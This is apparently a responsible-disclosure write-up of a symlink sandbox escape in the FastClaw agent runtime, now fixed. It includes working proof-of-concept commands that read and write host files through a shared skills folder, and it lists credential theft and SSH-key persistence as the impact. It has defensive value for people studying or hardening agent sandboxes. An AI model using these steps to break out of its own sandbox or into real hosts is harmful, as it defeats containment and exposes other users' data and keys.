---
title: "How a Symlink Broke Out of the Agent Sandbox"
description: "A read-write skills folder shared between a Docker sandbox and its host let a sandboxed AI agent turn one `ln -s` into host-level read and write access — CWE-61, one path, two namespaces, and a fix that moved the boundary into the kernel."
date: "2026-12-11"
author: "Jason W"
category: "code"
tags:
  - sandbox-escape
  - symlink
  - cwe-61
  - ai-agents
  - fastclaw
  - vulnerability-disclosure
---

> **Status:** reported privately on 2026-12-09, fixed the same day in `v1.7.6` (commit `12f5133`), and independently verified by re-running the original PoC against the patched binary.
>
> **Target:** FastClaw `v1.7.5` (commit `4b033ad`), official release binary, `FASTCLAW_SANDBOX_ENFORCE=1`.

## Why I went looking

Recently I've been reading sandbox escape reports as they come out, and one of them stayed with me.

[CVE-2026-57825](https://www.cve.org/CVERecord?id=CVE-2026-57825) — opam, the OCaml package manager, before 2.5.2. CVSS 5.7, medium, nothing headline-grabbing. Symlinks were mishandled while processing `.install` files, and the whole exploit is two declarations:

```yaml
# test.opam
install: ["sh", "-c", "ln -s \"$HOME\" \"%{share}%/blah\""]

# test.install
share_root: ["test" {"blah/pwnd"}]
```

The install hook turns `blah` into a symlink to `$HOME`. Then the "place this file here" feature writes `pwnd` to `blah/pwnd`. The kernel follows the link, and the file ends up in the user's home directory instead of inside the sandbox.

No kernel exploit, no namespace trick — two text files, one `ln -s`, and a process with higher permissions opening a path that someone else chose.

That's CWE-61, a category that has existed since the 1990s. What made me re-read the advisory was where the bug actually was: **not in the sandbox, and not in the file-placement feature, but in the way the two fit together.**

So I wrote down the pattern:

1. Someone untrusted can create files in a directory.
2. A process with more permissions then writes files into that same directory, using a path.
3. The path is checked as **text**, but the kernel reads it as a **location on disk**.

Wherever all three are true, this bug exists. And a lot of AI agent platforms shipping right now have exactly this layout: a container for the agent, a shared folder mounted read-write so the agent can keep its files and install skills, and a gateway on the host that reads and writes those files for it. **The shared folder is the feature. The boundary around it is what breaks.**

So I went looking. I used **DeepSeek as a coding agent inside a Linux VM**: it read the code, wrote test scripts and ran them. That fits the tedious half of the work — finding every place where an untrusted path reaches a process with more permissions. This writeup covers what I found in [FastClaw](https://github.com/fastclaw-ai/fastclaw), plus everything that didn't work, because that part is usually left out.

---

## TL;DR

The AI agent runtime I was testing gave its agents a Docker sandbox. Inside it, `/root/.agents/skills` was a **folder mounted read-write** from the host's per-user skills directory. That makes sense: agents need to install their own skills and have them survive a restart.

The problem was the host-side code that writes into that folder. It built the path with `filepath.Join`, checked it with a **string prefix match**, and called `os.WriteFile`. No `EvalSymlinks`. No `O_NOFOLLOW`. No `openat2(RESOLVE_BENEATH)`.

So the agent creates a symlink in a folder it controls, and the host process follows it.

```
container:  ln -s /root /root/.agents/skills/zzh
            ↓ (same folder, mounted read-write)
host:       write_file("skills/zzh/anything") → /root/anything
```

That gave me read and write access to any file the gateway user could reach: the SQLite database holding API keys, other users' workspaces, `~/.ssh`.

**The symlink itself is the boring part.** What matters is that the same path returned *different results* depending on whether the host or the container opened it. That difference is what makes agent sandboxes harder than ordinary container isolation.

---

## The target

FastClaw is a Go agent runtime: one binary, many agents, each with its own skills, tools and memory.

Two things made it worth testing. First, it treats the sandbox as a **security boundary**, not a convenience: `FASTCLAW_SANDBOX_ENFORCE=1` is documented as the setting that keeps every `exec` and file call inside the container. Breaking that is a vulnerability, not a misconfiguration. Second, it's **built for many users on one host**: one gateway, many users. So an escape reaches other people, not just the agent's own machine.

The architecture that matters is small:

```
host (gateway process, uid = service account)
 ├── ~/.fastclaw/fastclaw.db            ← users, agents, API keys, sessions
 ├── ~/.fastclaw/users/<uid>/skills/    ← per-user skills  ──┐
 ├── ~/.fastclaw/workspaces/<agent>/... ← per-agent files   ──┤  mounted
 └── docker
      └── sandbox container (per agent+session, idle-TTL evicted)
           ├── /workspace              ← read-write, from workspaces/
           └── /root/.agents/skills    ← read-write, from users/<uid>/skills/
```

Those last two are the important ones. They're the only places where **the container can write, and the host sees the same files**.

---

## Recon: mapping the isolation surface

The question that matters isn't "can the container reach the host kernel." It's **"does host-side path resolution behave identically to container-side path resolution?"** If a path means something different to the two sides, the sandbox leaks even with perfect kernel isolation.

Standard checks inside the container:

```sh
id; uname -a; cat /proc/self/status | grep -i cap
grep -E 'Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/attr/current
lsns
```

Encouraging for the defender:

- `uid=0(root)` inside, but capabilities were the Docker default set `00000000a80425fb` — **no `CAP_SYS_ADMIN`, no `CAP_DAC_READ_SEARCH`**
- `seccomp` mode 2 with one filter
- AppArmor `docker-default (enforce)`
- Separate `mnt`/`pid`/`net`/`ipc`/`uts`/`cgroup` namespaces, but **no separate user namespace**
- Kernel hardened: `dmesg_restrict=1`, `kptr_restrict=1`, `ptrace_scope=2`, `perf_event_paranoid=2`, `unprivileged_bpf_disabled=2`, `fs.protected_symlinks=1`, `fs.protected_hardlinks=1`
- `/proc/sys`, `/sys`, `/sys/fs/cgroup` all read-only
- No `docker.sock`, no `containerd.sock` — a full-filesystem scan for unix sockets came back empty

And the mount table, which turned out to be the interesting part:

```
/dev/sda3 /workspace             ext4 rw
/dev/sda3 /root/.agents/skills   ext4 rw
/dev/sda3 /skills/*              ext4 ro
```

Two folders from the same host filesystem, mounted read-write. Both writable from inside. Both visible on the host.

The mount root is pinned, though: `../` inside the mount can't climb above the mount point. So simply walking up to the host root doesn't work.

---

## What didn't work

Writeups that jump straight to the payoff are misleading, so here is the count: **I tried fifteen things before one worked.**

**Kernel and privilege escalation — all blocked.** `mknod` for a block device worked (`CAP_MKNOD` was present), but `dd` returned `EPERM`: the device cgroup refused it. So reading the disk directly with `debugfs` was out. `unshare(CLONE_NEWUSER)` returned `EPERM`, which on its own blocks most public overlayfs and mount-based techniques. `/proc/sys` was read-only, so no `core_pattern` hijack. cgroup v2, so no `release_agent`. `unprivileged_bpf_disabled=2`. And the only service listening on the Docker gateway was Squid 3.5.27 on ports 80, 443 and 3128.

I didn't run kernel exploits (`nf_tables`, `io_uring`, `overlayfs`) or an attack on the Squid proxy. The host was shared: if one of those failed, it could take the whole machine down and kill other people's sessions. So those are untested, not ruled out.

**Network — also blocked.** Only the gateway had open ports. `http://127.0.0.1:2375` returned `ERR_ACCESS_DENIED` rather than `ERR_CONNECT_FAIL`, meaning the proxy blocked it before even connecting, so I couldn't use it to test which ports were open. The cloud metadata endpoint was denied too. No usable SSRF.

**Application layer.** `search_skills` found no ready-made malicious skill. `install_skill` rejected both a hub name and a package I built locally, because it only accepts remote repositories.

Then this one, which changed everything:

```
write_file(path="skills/../probe.txt", content="probe-a")
→ Written 7 bytes to skills/../probe.txt
```

It worked — but the file landed at `/workspace/probe.txt`, **inside the container**. The `..` was cleaned up and resolved back into the sandbox.

That told me two things. There *is* a defense against path traversal: the `..` gets normalized. But that defense works on **text**. It says nothing about what the filesystem will actually do with the path.

`..` is text. A symlink is a real object on disk. The check only covered the text.

---

## The breakthrough: one path, two namespaces

This is where it got interesting.

I put a symlink in the workspace, pointed it at `/proc/1/comm`, and read it three different ways:

```sh
ln -sfn /proc/1/comm /workspace/lnk_comm
```

- `cat /workspace/lnk_comm` in the container shell → `tail` (the container's PID 1)
- `read_file("/workspace/lnk_comm")` **tool** → `tail`
- `read_file("/etc/passwd")` **tool** → the container's `/etc/passwd`

So for ordinary paths, the file tools run **inside the container**. That ruled out the obvious idea: *make the host-side code follow a symlink planted in the workspace*.

But that conclusion was too broad, and I almost stopped there. The correction came from noticing that `/root/.agents/skills` is *also* a host folder mounted into the container, and that the platform's own docs tell agents to create skills by calling `write_file` with a `skills/<name>/...` path.

If skills written by the agent have to survive, something on the host must be writing them. Which means paths starting with `skills/` might be handled differently from everything else.

### Test 1: does the host write it?

```sh
write_file(path="skills/probe-b/SKILL.md", content="...")
```

Response:

```
Written 50 bytes to <data-root>/users/<uid>/skills/probe-b/SKILL.md
```

That's a **host** path. Inside the container, `<data-root>` doesn't even exist.

The write happened on the host.

### Test 2: does the host read it?

```sh
mkdir -p /root/.agents/skills/zzprobe
ln -sfn /proc/1/comm /root/.agents/skills/zzprobe/SKILL.md
```

Container-side `cat` → `tail` (container PID 1). Then `load_skill("zzprobe")` → **`systemd`**.

Same path. Same instant. Two different answers.

`tail` is the container's init process. `systemd` is the host's. The host-side skill loader had opened a path inside a folder I controlled and followed my symlink, on the host's filesystem.

That's the basic capability: **reading any file on the host, using a symlink the agent can create.**

---

## The escape

Once you have a host-side read that follows symlinks, the write is the same bug in the opposite direction: point the link at a directory, then write through the `skills/` prefix.

```sh
cd /root/.agents/skills
ln -sfn /root zzh
```

```sh
write_file(path="skills/zzh/hack from sandbox", content="hack from sandbox")
```

```
Written 17 bytes to <data-root>/users/<uid>/skills/zzh/hack from sandbox
```

The host process combined `<skills-root>` with `zzh/hack from sandbox`, called `open()`, hit the `zzh` symlink, followed it to `/root`, and wrote the file there.

Now verification, which is the part that matters. One ambiguous read proves nothing:

```sh
ls -la '/root/hack from sandbox'     # inside container → No such file
```

Right: the file is on the host, not in the container. Then read it back through the host-side loader:

```sh
mkdir -p zzverify
ln -sfn '/root/hack from sandbox' zzverify/SKILL.md
```

```
load_skill("zzverify")  →  hack from sandbox
```

Write, then read. The container can't see the file; the host produced it.

### Proving it's really the host

A different string is not proof. I needed something that shows which machine actually answered, and that a helper container couldn't fake.

```
file                  container view        tool view (host side)
/proc/1/comm          tail                  systemd
/proc/1/cgroup        0::/                  0::/init.scope
```

`init.scope` belongs to a real systemd init. No container produces that. The reader was the host itself.

Next, a random string to rule out caching: I wrote `PROOF-9f3a2c7d-OK` to a random filename on the host, symlinked a fake skill to it, and read it back through the loader. It returned exactly that string, so it was not stale and not cached.

Finally, a cleanup test: I deleted every intermediate file, rebuilt the symlink from scratch under a new name, and read it again. Still there. The file on the host is real and does not depend on the links that created it.

---

## Reproducing on a stock open-source build

One result from a custom setup is easy to wave away as "that must be how they deployed it." So the next step was to reproduce it on a clean install of the public release.

Fresh VM, official binary, no changes:

- FastClaw v1.7.5 (release binary), commit `4b033ad`
- Ubuntu 26.10 arm64, Docker 29.7.2
- Sandbox image `debian:bookworm-slim`
- `FASTCLAW_SANDBOX_ENABLED=1`, `FASTCLAW_SANDBOX_BACKEND=docker`, `FASTCLAW_SANDBOX_ENFORCE=1`

The same sequence, in one agent turn:

```
exec       → ln -sfn /etc /root/.agents/skills/zzr
             ln -sfn /home/<user> /root/.agents/skills/zzw
read_file  → skills/zzr/hostname
write_file → skills/zzw/ESCAPED_PROOF
```

Results:

```
read_file   → lima-default              # the HOST hostname
write_file  → Written 17 bytes to .../skills/zzw/ESCAPED_PROOF
```

In that same turn, the sandboxed `exec` reported its own hostname, a container ID (`4d58a62ca871`), and `cat /etc/hostname` inside the container agreed. The `read_file` result, `lima-default`, is the host's. Two different machines in one transcript.

On the host:

```
-rw-r--r-- 1 <user> <user> 17 /home/<user>/ESCAPED_PROOF
hack from sandbox
```

Outside `~/.fastclaw`, owned by the gateway user, in a directory the container cannot see. **Official release binary, sandbox enforcement on.**

To be precise about scope: I verified the Docker backend. I did **not** test the E2B or boxlite backends, and I make no claim about them.

---

## The fix — and verifying it actually works

The maintainer fixed this the same day I reported it, and shipped it as **v1.7.6** (commit `12f5133`). The `v1.7.6` tag points at exactly that commit, with no other changes in between. From report to release: about four hours.

I sent the report by direct message and got a reply the same afternoon — translated from Chinese: *"Thanks for the feedback — I'll look into it."*

It's the right approach. Instead of adding more string checks, it moves the boundary into the kernel.

- **`os.OpenRoot` throughout.** Host-side skill and workspace operations now start from a root handle, so `..` and absolute paths are resolved by the kernel relative to that root, not by joining strings.
- **Symlinks are rejected outright.** `Lstat` walks each part of the path and refuses `os.ModeSymlink`, including **dangling** links. That case matters: `EvalSymlinks` alone reports a dangling link as "file not found" and lets it through, and a dangling link is exactly what you plant before the target file exists.
- **Both directions covered.** `writeSkillToHost`, `resolvePathSandboxed`, `load_skill`, `SkillsLoader`, plus `workspace.LocalFS`, `SnapshotWorkspace` and `WorkspaceSync` — the read path I found, the write path, and several neighbours I hadn't got to.
- **The mount side is hardened too.** `DockerSandbox.Create` and `appendSkillMounts` now resolve paths and skip symlinked entries before passing `-v` to Docker, so a planted link can't become a mount at all.
- **Six new test files** for this class alone (`sandbox_escape_test.go`, `symlink_security_test.go`, `localfs_security_test.go`, and three more).

I re-ran the exact same PoC against the new binary — same VM, same `SANDBOX_ENFORCE=1`, same `debian:bookworm-slim`, same agent, same scripted tool calls:

```
exec        → ln -sfn /etc /root/.agents/skills/zzr ; ln -sfn /home/<user> /root/.agents/skills/zzw
              (succeeded — the symlinks really did get created)
read_file   → skills/zzr/hostname
              access denied: path is outside the allowed sandbox directory
write_file  → skills/zzw/ESCAPED_PROOF
              access denied: path is outside the allowed sandbox directory
```

And on the host: no `ESCAPED_PROOF`, while the symlinks are still physically present in the skills directory —

```
lrwxrwxrwx 1 root root  4  zzr -> /etc
lrwxrwxrwx 1 root root 19  zzw -> /home/<user>
```

That is what a good fix looks like. The *ability to create the symlink is still there* — of course it is, `symlink(2)` is an ordinary system call and the folder stays writable by design, because agents need to install skills. What changed is that the process with more permissions no longer follows it. The check moved from "does this text look safe" to "does the resolved path stay inside the root."

---

## Root cause

Three conditions, all necessary:

**1. A shared folder the container can write to, and the host can also see.**

The per-user skills directory is mounted read-write into the container so agents can install skills that survive:

```go
// internal/sandbox/docker.go
if s.userSkillsHostDir != "" {
    if err := os.MkdirAll(s.userSkillsHostDir, 0o755); err == nil {
        args = append(args, "-v",
            fmt.Sprintf("%s:/root/.agents/skills:rw", s.userSkillsHostDir))
    }
}
```

**2. A host-side process with more permissions that opens paths the agent controls.**

`write_file` and `read_file` send the `skills/` prefix to host filesystem operations. That's deliberate, because skills have to outlive a throwaway container. But it means the gateway process, running as the service account, calls `open()` on a path the agent controls.

**3. Path handling that works on text instead of on the filesystem.**

```go
// internal/agent/tools/file.go — writeSkillToHost
full := filepath.Join(root, filepath.Clean(path))
...
if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil { ... }
if err := os.WriteFile(full, []byte(content), 0o644); err != nil { ... }
```

```go
// internal/agent/tools/file.go — resolvePathSandboxed
absRoot, err := filepath.Abs(sandboxRoot)
absFull, err := filepath.Abs(full)
if !strings.HasPrefix(absFull, absRoot+string(filepath.Separator)) && absFull != absRoot {
    return "", errOutsideSandbox
}
```

`filepath.Clean` tidies up `..` as text. `filepath.Abs` makes the path absolute as text. `strings.HasPrefix` compares as text. **Nothing ever asks the filesystem.** `EvalSymlinks` is never called, and `O_NOFOLLOW` is never used.

The same code returned `access denied: path is outside the allowed sandbox directory` for `skills/../probe.txt`, and `Written 17 bytes to <host path>` for `skills/zzh/...`. The defense was real. It was just checking the wrong thing.

---

## Same shape as CVE-2026-57825

Side by side, the two are structurally the same.

- **Untrusted input.** opam: a package definition (`test.opam` / `test.install`). FastClaw: a chat message that steers the model into a tool call.
- **Writable shared directory.** opam: the build sandbox's `%{share}%`. FastClaw: `/root/.agents/skills`, bind-mounted RW from the host.
- **Privileged actor.** opam: the opam process placing files inside the sandbox. FastClaw: the gateway writing `skills/<name>/...` on the agent's behalf.
- **Missing check.** Both: no symlink resolution on the final write.
- **What it gets you.** opam: write into `$HOME`. FastClaw: read *and* write anywhere the gateway user can reach.

Same CWE. Same three conditions. Same one-line trick: `ln -s`.

The differences change how bad it is, not what kind of bug it is. opam's sandbox protects a build directory from a package you chose to install, which needs user action (`UI:R`) and stays in scope (`S:U`) — hence 5.7. FastClaw's sandbox is a boundary between users, reachable by a message anyone can send, and the damage crosses from the container into the host (`UI:N`, `S:C`) — hence 9.9. opam's bug could only write files, not read them (`C:N`). FastClaw's read path has the identical flaw, which makes it `C:H`.

**The lesson is that this bug does not belong to one codebase; it belongs to a design.** If a process with more permissions reads or writes files by path inside a folder that untrusted code can write to, you have it — and you'll have it again every time someone adds a feature that touches that folder. opam had it in the `.install` path. FastClaw had it in `write_file` and `load_skill`.

---

## "But symlinks are the user's trust boundary"

The codebase says so, in a comment on the workspace path resolver:

```go
// resolvePath joins scopeDir with path and rejects attempts to escape via
// "..". Any symbolic link inside the scope dir is left alone — escape via
// symlinks is a filesystem-level trust boundary users control.
```

For a single-user desktop tool that's a fair position: if *you* plant a symlink in *your own* workspace, following it does what you asked for.

In a sandbox it's the opposite. The one creating the symlink isn't the user. It's model output, steered by whatever arrived in the chat window: a stranger's Telegram message, an uploaded document, a fetched page. `FASTCLAW_SANDBOX_ENFORCE=1` promises to keep that party contained, and a host process that follows symlinks breaks that promise without touching the kernel at all — which is why my first fifteen attempts, all aimed at the kernel, all failed.

---

## Impact

From inside the sandbox, as the gateway user, an attacker-controlled agent can:

- Read `fastclaw.db` — every user record, agent config, session, and **API key**
- Read other tenants' workspaces under `workspaces/` — cross-tenant data access
- Read `~/.ssh/`, cloud credential files, shell history, browser profiles
- Write `~/.ssh/authorized_keys`, cron entries, or shell rc files — **host persistence**
- Overwrite other agents' skills, poisoning every tenant that shares the host

The only precondition is one turn of agent execution with tool access. On any deployment where agents talk to untrusted people, that's one convincing message away.

---

## What a correct fix looks like

The lasting answer is not "add a check where the bug was." It's:

**Never let the kernel follow a link.** Use `openat2(2)` with `RESOLVE_BENEATH | RESOLVE_NO_SYMLINKS`, or walk the path one part at a time with `openat(dirfd, part, O_PATH|O_NOFOLLOW)` and create the last part with `O_CREAT|O_EXCL|O_NOFOLLOW`. This is also the only way to close the gap between the moment you check a path and the moment you write to it.

**Reject symlinks** in any folder shared with the agent. Skills never legitimately need them. `lstat` every part of the path and refuse if any is a link, including dangling ones.

**Don't mount it read-write.** Move installs behind a validated API, or use a drop directory the host copies from with `O_NOFOLLOW`.

**Limit the damage either way.** Run the gateway as a dedicated user that can't read other users' home directories, so the next path bug doesn't automatically reach everyone.

---

## Disclosure

- **Affected:** FastClaw v1.7.5 (commit `4b033ad`) and `dev` HEAD `386c20c`. Likely earlier releases too — I did not bisect.
- **Reported:** 2026-12-09, privately to the maintainer, with the technical summary, the affected code locations, and reproduction steps.
- **Acknowledged:** the same afternoon.
- **Fixed:** the maintainer wrote the fix independently. Commit `12f5133`, 2026-12-09 19:22 +0800, released as **v1.7.6** seven minutes later.
- **Verified fixed:** re-ran the identical PoC against the v1.7.6 binary. Both the host-side read and the host-side write are now refused, while the symlinks themselves still get created.

---

*Thanks for reading. If you're building agent platforms, the thing I'd take away is this: audit every place where host code resolves a path that model output can influence. That's where these bugs live.*